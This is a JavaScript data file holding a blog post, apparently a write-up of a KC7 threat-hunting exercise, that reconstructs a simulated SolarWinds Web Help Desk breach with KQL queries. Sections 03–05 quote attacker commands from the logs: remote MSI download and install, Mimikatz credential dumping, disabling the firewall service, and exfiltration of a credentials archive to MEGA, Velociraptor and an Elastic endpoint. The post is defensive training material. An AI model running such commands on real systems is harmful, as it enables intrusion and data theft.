/**
 * Post: The Valdoria Heist: Hunting a SolarWinds WHD Intrusion, Hidden QEMU VMs, and Multi-Channel Exfil
 */
window.PL1_POSTS.push({
  slug: "bank-of-valdoria-heist-writeup",
  title: "Hunting a simulation of the SolarWinds WHD multi-stage intrusion",
  subtitle: "Working cold inside a 6.9-million-row KC7 dataset with zero guided hints: pivoting past broken alert templates and noisy workstation red herrings to reconstruct a full SolarWinds Web Help Desk breach.",
  date: "2026-05-11",
  readTime: "18 min read",
  category: ["THREAT HUNTING", "WRITE-UP"],
  mitre: ["T1190", "T1003.001", "T1562.004", "T1564.006", "T1219", "T1567.002"],
  summary: "Tracing an unauthenticated SolarWinds Web Help Desk exploit through PsExec lateral movement, Velociraptor C2, hidden QEMU Linux VM persistence, and triple-channel financial credential exfiltration.",
  sections: [
    {
      id: "starting-cold",
      heading: "01. Starting Cold in a 6.9-Million-Row Dataset",
      blocks: [
        {
          type: "p",
          text: "KC7's **The Valdoria Heist: A Financial Thriller** (`BankOfValdoria` database, covering `2026-01-10` through `2026-02-01` across 150 employees, 15 servers, and 151 workstations) drops you into an unguided investigation with zero step-by-step hints. Even the `ALittleHelp` reference table is incomplete and still mentions two legacy table names (`Hosts` and `OutboundNetworkEvents`) that do not exist in this cluster."
        },
        {
          type: "p",
          text: "When a case starts without breadcrumbs, the first job is mapping what telemetry actually exists (`16` tables totaling nearly `7` million rows, over `5.6` million in `NetworkFlow` alone) and checking whether any EDR alerts fired before digging blindly through process logs."
        },
        {
          type: "code",
          language: "kql",
          title: "01_inventory_alerts_and_lsass_pivot.kql",
          code: `// 1. Inventory all tables and row counts before writing queries
search * | summarize count() by $table

// 2. Inspect EDR detections
SecurityAlerts
| project timestamp, alert_type, severity, description, indicators
| order by timestamp asc

// 3. Resolve the broken {{hostname}} template via exact filename match (avoids 156 lsass.exe hits)
FileCreationEvents
| where filename == "lsass.dmp"
| project creation_time, hostname, username, process_name, path, sha256
| order by creation_time asc`
        },
        {
          type: "p",
          text: "`SecurityAlerts` contains only **4** High-severity alerts (`2026-01-11 14:35:33Z`, `2026-01-12 10:34:15Z`, `2026-01-13 22:56:33Z`, and `2026-01-15 10:38:18Z`), all flagging MITRE technique **`T1003.001`** (`OS Credential Dumping: LSASS Memory`) and file path `C:\\ProgramData\\lsass.dmp`. There is one deliberate catch: the alert `indicators` template failed to expand and literally reads `hostname: \"{{hostname}}\"`."
        },
        {
          type: "p",
          text: "That brings up our first real hunting habit. Searching `FileCreationEvents | where filename has \"lsass\"` returns **156** benign `C:\\Windows\\System32\\lsass.exe` events. Switching to an exact match on `filename == \"lsass.dmp\"` strips out the noise and immediately gives us three compromised internal servers in `bankofvaldoria.local`: **`WHD-PROD-01`** (`10.10.3.1`, first dump `2026-01-11 14:35:12Z`), **`FS-01`** (`10.10.3.3`, `2026-01-12 10:33:17Z`), and **`MON-01`** (`10.10.3.4`, `2026-01-12 16:14:06Z`)."
        }
      ]
    },
    {
      id: "cutting-through-noise",
      heading: "02. Cutting Through Red Herrings and the Unowned Laptop Trap",
      blocks: [
        {
          type: "p",
          text: "Before diving into process trees, it pays to check which tables actually cover those three internal servers (`10.10.3.1`, `10.10.3.3`, `10.10.3.4`). In unguided datasets, half the tables exist purely to waste time if you assume phishing or VPN brute forcing without verifying."
        },
        {
          type: "p",
          text: "Checking `Email` (`6,954` rows) shows `551` `SUSPICIOUS` and `358` `BLOCKED` messages with tempting lures, while `VPNAuthEvents` (`857` rows) shows `42` failed US logins. Cross-checking both against threat actor infrastructure and the three compromised servers returns zero overlap. Likewise, `FirewallEvents` (`17,172` rows), `OutboundHTTPEvents` (`11,100` rows), and `DnsEvents` (`36,623` rows) only capture workstation or edge chatter and have zero entries for `WHD-PROD-01`, `FS-01`, or `MON-01`."
        },
        {
          type: "callout",
          variant: "warning",
          label: "NOISE TRAPS TO WATCH FOR",
          items: [
            "**The `DGN6-LAPTOP` (`username == \"-\"`) trap:** Malicious commands on all three servers execute under `username == \"-\"`. Querying `ProcessEvents | where username == \"-\"` globally dumps `1,827` rows flooded by benign system chatter on **`DGN6-LAPTOP`** (`10.10.16.1`), the single unowned endpoint in `DeviceInfo` (`151` endpoints vs. `150` `Employees`). Always scope by server hostname.",
            "**Substrings like `has \"lsass\"` and `has \"mpssvc\"`:** `filename has \"lsass\"` pulls 156 `lsass.exe` rows, and `process_commandline has \"mpssvc\"` pulls over 1,000 benign `svchost.exe -k netsvcs -s MpsSvc` startups on `External-Firewall` and `Internal-Firewall`.",
            "**Distraction telemetry:** `Email` and `VPNAuthEvents` contain realistic corporate phishing and failed-auth background noise completely unrelated to the server intrusion."
          ]
        },
        {
          type: "p",
          text: "Once we filter `ProcessEvents` (`594,159` rows) strictly to `hostname in (\"WHD-PROD-01\", \"FS-01\", \"MON-01\")` and `username in (\"-\", \"svc-monitoring\")`, the haystack shrinks from half a million rows down to the exact **88** attacker process executions."
        }
      ]
    },
    {
      id: "initial-access-whd",
      heading: "03. Rewinding to Initial Access: SolarWinds WHD and External Recon",
      blocks: [
        {
          type: "p",
          text: "Sorting those 88 malicious events chronologically puts the earliest execution on **`WHD-PROD-01`** at `2026-01-10 09:01:07Z`: `msiexec /q /i https://files.catbox.moe/kdg9wt.msi`, which drops `C:\\Users\\Public\\tmp9fc.msi`. Why did execution start on a public-facing SolarWinds Web Help Desk server?"
        },
        {
          type: "p",
          text: "To answer that cleanly, we pivot to `InboundHTTPEvents` (`7,438` rows) and `PassiveDns` (`59` rows). Notice why searching `url has \"whd\"` in `InboundHTTPEvents` is noisy: plenty of normal visitors browse `bankofvaldoria.com/whd` or blog links once. Grouping by `src_ip` (`count() > 1`) separates normal one-off requests from active scanners and attackers immediately."
        },
        {
          type: "code",
          language: "kql",
          title: "02_initial_access_and_auth_pivot.kql",
          code: `// 1. Find repeat external visitors instead of matching noisy /whd URLs
InboundHTTPEvents
| summarize Cnt=count(), First=min(timestamp), Last=max(timestamp), Urls=dcount(url) by src_ip
| where Cnt > 1
| order by Cnt desc

// 2. Trace every HTTP request from the three outlier attacker IPs
InboundHTTPEvents
| where src_ip in ("91.192.103.48", "185.220.100.240", "162.247.74.27")
| project timestamp, method, src_ip, url, status_code, user_agent
| order by timestamp asc

// 3. Check external and lateral logins touching the compromised servers
AuthenticationEvents
| where src_ip in ("91.192.103.48", "185.220.100.240", "162.247.74.27")
   or username in ("svc-whd", "svc-monitoring")
| project timestamp, hostname, src_ip, username, result, description
| order by timestamp asc`
        },
        {
          type: "p",
          text: "Every single benign visitor has `Cnt == 1`, leaving **three** clear attacker IPs (`185.220.100.240` with 28 requests, `162.247.74.27` with 18, and `91.192.103.48` with 14), all sharing an archaic forged User-Agent (`Mozilla/5.0 (Windows NT 5.2; ca-ES; rv:1.9.1.20) Gecko/2022-11-01 21:40:03 Firefox/4.0`). Cross-checking `DomainRegistrations` (`actor_id == 2`) and `PassiveDns` ties those same three IPs to four staged attacker domains registered between January 7 and January 9: `files.catbox.moe`, `sfudhfhsdfiuhsdfuihs.supabase.co`, `auth.dtgkgroy.workers.dev`, and `v3-api.moomoocow.com`."
        },
        {
          type: "p",
          text: "Looking at `2026-01-10` in `InboundHTTPEvents` catches the exact moment of compromise. At `09:00:00Z`, `162.247.74.27` sends an HTTP typo probe to `https://whd-prod-01.bankofvaldoria.com/ap/submitTicketttt` (`200`). Thirteen seconds later (`09:00:13Z`), they correct it to the real unauthenticated exploit endpoint: **`https://whd-prod-01.bankofvaldoria.com/api/submitTicket`** (`200`). Fifty-four seconds after that request, `msiexec` executes on `WHD-PROD-01`."
        },
        {
          type: "p",
          text: "The third query in that block confirms direct follow-on access in `AuthenticationEvents` (and `NetworkFlow` on port `3389`): on `2026-01-11 14:36:10Z`, **`91.192.103.48`** authenticates directly into `WHD-PROD-01` (`10.10.3.1`) over RDP using service account **`svc-whd`** (`Successful Login`)."
        }
      ]
    },
    {
      id: "evasion-lateral-persistence",
      heading: "04. Defense Evasion, PsExec Pivoting, and Hidden QEMU Persistence",
      blocks: [
        {
          type: "p",
          text: "With `WHD-PROD-01` compromised, the attacker runs the same modular post-exploitation playbook across all three servers (`WHD-PROD-01`, `FS-01`, and `MON-01`). Inspecting the full 88-row `ProcessEvents` timeline reveals a few subtle details worth calling out."
        },
        {
          type: "code",
          language: "kql",
          title: "03_post_exploitation_persistence_and_lateral.kql",
          code: `// Reconstruct the exact attacker execution sequence across all 3 servers
ProcessEvents
| where hostname in ("WHD-PROD-01", "FS-01", "MON-01")
| where username in ("-", "svc-monitoring")
| project timestamp, hostname, parent_process_name, process_name, process_commandline
| order by timestamp asc`
        },
        {
          type: "p",
          text: "**Double-Base64 PowerShell and Mixed Encoding (`UTF-8` vs. `UTF-16LE`):** Four separate PowerShell commands wrap Base64 inside another outer Base64 `-Command` wrapper (`[System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String(...))` feeding `powershell.exe -ExecutionPolicy Unrestricted -encodedCommand ...`). Three inner payloads are UTF-8 discovery scripts (`Get-ComputerInfo | ConvertTo-Json -Compress`, `Get-ADcomputer -Filter *`, `Get-ADGroupMember \"Domain Admins\"`), while the fourth switches its inner encoding to standard PowerShell UTF-16LE Base64 for **`Invoke-Mimikatz -Command \"privilege::debug\" \"sekurlsa::logonpasswords\"`**, alongside LSASS memory dumps to `C:\\ProgramData\\lsass.dmp` and `C:\\ProgramData\\credentials_export.txt`."
        },
        {
          type: "p",
          text: "**Disabling Defender and the Firewall Service Driver:** Besides flipping Windows Defender registry settings (`DisableAntiSpyware`, `DisableRealtimeMonitoring`, `DisableBehaviorMonitoring`), the actor explicitly disables the Windows Defender Firewall driver registry key (`Start = 4`) before stopping the service: `reg add \"HKLM\\\\SYSTEM\\\\CurrentControlSet\\\\Services\\\\mpssvc\" /v Start /t REG_DWORD /d 4 /f`, followed by `sc stop mpssvc`. (Note the escaped double backslashes `HKLM\\\\SYSTEM\\\\CurrentControlSet\\\\Services\\\\mpssvc` preserved in the logged command line.)"
        },
        {
          type: "p",
          text: "**Lateral Movement via PsExec:** Armed with harvested credentials, the operator pivots from `WHD-PROD-01` (`10.10.3.1`) over SMB (`445`) using Sysinternals **`PsExec.exe`** and service account **`svc-monitoring`**, hitting `FS-01` (`10.10.3.3`) on `2026-01-10 10:24:36Z` (and again on `2026-01-13`) and `MON-01` (`10.10.3.4`) on `2026-01-11 14:36:43Z`."
        },
        {
          type: "p",
          text: "**Dual-Use C2, Tunneling, and Hidden Linux QEMU VMs:** Next, they install **Velociraptor** silently from `sfudhfhsdfiuhsdfuihs.supabase.co/storage/v1/object/public/image/v4.msi`, dropping `velociraptor.exe` and **`client.config.yaml`** under `C:\\Program Files\\Velociraptor\\`, along with `C:\\ProgramData\\vscode.exe` and `C:\\ProgramData\\cloudflared.exe` for persistent tunneling. Most notably, on every server they drop `C:\\Users\\Public\\tmp\\qemu-system-x86_64.exe` and disk image `vault.db`, then create a nightly `21:00` `SYSTEM` scheduled task named **`TPMProfiler`** to run a hidden Linux VM with SSH port-forwarded on `tcp::22022-:22`."
        }
      ]
    },
    {
      id: "financial-theft-and-exfil",
      heading: "05. Financial Target Discovery and Triple-Channel Exfiltration",
      blocks: [
        {
          type: "p",
          text: "Once inside **`FS-01`**, the objective becomes obvious in `FileCreationEvents`. After generating directory inventories (`C:\\ProgramData\\file_inventory.csv`, `C:\\ProgramData\\cred_files.csv`), the attacker repeatedly reads sensitive banking records under `D:\\Shares\\FinancialData\\` (`Account_Database_Export.xlsx`, `Premium_Accounts_List.xlsx`, `Client_Security_Assessments_2025.pdf`) and four files inside `D:\\Shares\\FinancialData\\Credentials\\`: `Wire_Transfer_Credentials.xlsx`, `CoreBanking_Admin_Passwords.docx`, `OnlineBanking_Portal_Admins.xlsx`, and **`SWIFT_Operator_Credentials.txt`** (the exact key to fraudulent international interbank transfers)."
        },
        {
          type: "code",
          language: "kql",
          title: "04_credential_staging_and_exfiltration.kql",
          code: `// 1. Trace staged archives and credential reads on FS-01
FileCreationEvents
| where hostname == "FS-01" and username == "-"
| project creation_time, process_name, filename, path
| order by creation_time asc

// 2. Isolate exfiltration commands across all 3 servers (Jan 21 - Jan 23)
ProcessEvents
| where hostname in ("WHD-PROD-01", "FS-01", "MON-01")
| where process_commandline has_any ("upload", "mega", "elastic", "Compress-Archive", "exfil_pack1")
| project timestamp, hostname, process_name, process_commandline
| order by timestamp asc`
        },
        {
          type: "p",
          text: "On `2026-01-19 19:48:37Z`, they compress `D:\\Shares\\FinancialData\\Credentials\\*` into `C:\\ProgramData\\exfil_pack1.zip` and verify its SHA-256 hash. Then between `2026-01-21` and `2026-01-23`, across `WHD-PROD-01`, `FS-01`, and `MON-01`, they exfiltrate data through **three separate channels** so losing one still leaves the data out:"
        },
        {
          type: "p",
          text: "1. **Velociraptor C2 Upload:** `velociraptor.exe client --config C:\\Program Files\\Velociraptor\\client.config.yaml upload --file C:\\ProgramData\\exfil_pack1.zip --name client_credentials_2026.zip`.\n2. **MEGA Cloud Storage (`megacmd`):** Installs `https://mega.nz/OMEGAcmdSetup.exe` silently (`megacmd.exe /S`) and uploads `exfil_pack1.zip` into remote folder **`/HelpDeskPro_Credentials/`** via `mega-put`.\n3. **Elastic Cloud Free Trial Abuse:** Posts `Get-ComputerInfo | ConvertTo-Json -Compress` straight to an attacker-controlled **`Elastic`** SIEM trial instance (`https://elastic-trial-83233.es.us-central1.gcp.cloud.es.io/_bulk`) using a Bearer API key."
        },
        {
          type: "p",
          text: "Look at how tightly all of these TTPs align: SolarWinds WHD `/api/submitTicket` exploitation, `catbox.moe`/`supabase.co` MSI staging, `mpssvc` firewall tampering, Velociraptor (`client.config.yaml`), VS Code + `cloudflared`, nightly QEMU hidden Linux VMs (`TPMProfiler`), `megacmd`, and Elastic Cloud free-trial exfiltration. Every single artifact mirrors Microsoft Threat Intelligence's February 2026 advisory: **`Analysis of active exploitation of SolarWinds Web Help Desk`**."
        }
      ]
    },
    {
      id: "ledger-and-detections",
      heading: "06. Investigation Summary and Detection Takeaways",
      blocks: [
        {
          type: "p",
          text: "Below is the verified artifact summary tying the full `BankOfValdoria` intrusion back to concrete answers and host indicators:"
        },
        {
          type: "table",
          headers: ["Investigative Finding", "Artifact / Evidence", "Verified Value"],
          rows: [
            ["Initial Exploitation URL", "`InboundHTTPEvents` (`162.247.74.27`)", "`https://whd-prod-01.bankofvaldoria.com/api/submitTicket`"],
            ["Direct External Login IP", "`AuthenticationEvents` / `NetworkFlow` (`svc-whd` -> `3389`)", "`91.192.103.48`"],
            ["EDR Alert MITRE Technique", "`SecurityAlerts` (`lsass.dmp`)", "`T1003.001`"],
            ["Disabled Service Driver Registry Key", "`ProcessEvents` (`reg add ... /v Start /d 4`)", "`HKLM\\\\SYSTEM\\\\CurrentControlSet\\\\Services\\\\mpssvc`"],
            ["Lateral Movement Username", "`ProcessEvents` (`PsExec.exe` to `10.10.3.3` / `10.10.3.4`)", "`svc-monitoring`"],
            ["Hidden Linux VM Scheduled Task", "`ProcessEvents` (`qemu-system-x86_64.exe` at `21:00`)", "`TPMProfiler`"],
            ["Open-Source C2 Config File", "`ProcessEvents` (`velociraptor.exe client --config ...`)", "`client.config.yaml`"],
            ["Fraudulent Payment Credential File", "`FileCreationEvents` on `FS-01`", "`SWIFT_Operator_Credentials.txt`"],
            ["Cloud Storage Destination Folder", "`ProcessEvents` (`mega-put ... /HelpDeskPro_Credentials/`)", "`HelpDeskPro_Credentials`"],
            ["Abused Cloud SIEM Free Trial", "`ProcessEvents` (`Invoke-RestMethod` to `*.es.*.cloud.es.io/_bulk`)", "`Elastic`"],
            ["February 2026 Threat-Intel Report", "Microsoft Threat Intelligence advisory", "`Analysis of active exploitation of SolarWinds Web Help Desk`"]
          ]
        },
        {
          type: "callout",
          variant: "tip",
          label: "DETECTION IDEAS FROM THIS INTRUSION",
          items: [
            "**`msiexec.exe` fetching remote URLs:** Alert whenever `msiexec` launches with `http://` or `https://` package paths, especially targeting public file hosts (`catbox.moe`, `supabase.co`).",
            "**Firewall driver tampering (`mpssvc`):** Detect `reg.exe` setting `Start = 4` (`DISABLED`) under `Services\\mpssvc`, paired closely with `sc stop mpssvc`.",
            "**QEMU hypervisors running from public/temp folders:** Hunt any execution of `qemu-system-*.exe` outside known dev/sandbox hosts, or scheduled tasks containing `hostfwd=tcp::`.",
            "**Server-originated cloud exfil & SIEM trial uploads:** Baseline internal servers so unexpected outbound calls to `mega.nz`, `megacmd`, `velociraptor.exe ... upload`, or `*.cloud.es.io/_bulk` immediately page triage."
          ]
        }
      ]
    }
  ]
});
